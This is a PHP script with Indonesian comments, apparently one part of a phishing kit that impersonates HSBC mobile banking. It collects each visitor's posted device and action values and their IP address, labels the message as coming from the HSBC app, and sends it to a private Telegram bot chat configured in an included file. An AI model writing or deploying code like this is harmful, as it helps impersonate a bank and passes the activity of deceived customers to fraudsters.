<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php"; 

// Data dari request
$device = $_POST['device'] ?? 'Unknown';
$action = $_POST['action'] ?? 'Unknown';
$ip = $_SERVER['REMOTE_ADDR'];
$date = date('Y-m-d H:i:s');

// Pesan yang akan dikirim
$message = "*Aplikasi HSBC* \n\n";
$message .= "*Waktu:* $date \n";
$message .= "*Perangkat:* $device \n";
$message .= "*Aksi:* $action \n";
$message .= "*IP Address:* $ip \n\n";
$message .= "Mobile Banking HSBC";

// Encode pesan untuk URL
$message = urlencode($message);

// URL API Telegram
$telegramUrl = "https://api.telegram.org/bot{$id_bot}/sendMessage?chat_id={$telegram_id}&text={$message}&parse_mode=Markdown";

// Kirim request ke API Telegram
$response = file_get_contents($telegramUrl);

// Berikan response
if ($response === FALSE) {
    echo "Gagal mengirim notifikasi ke Telegram";
} else {
    echo "Notifikasi terkirim";
}
?>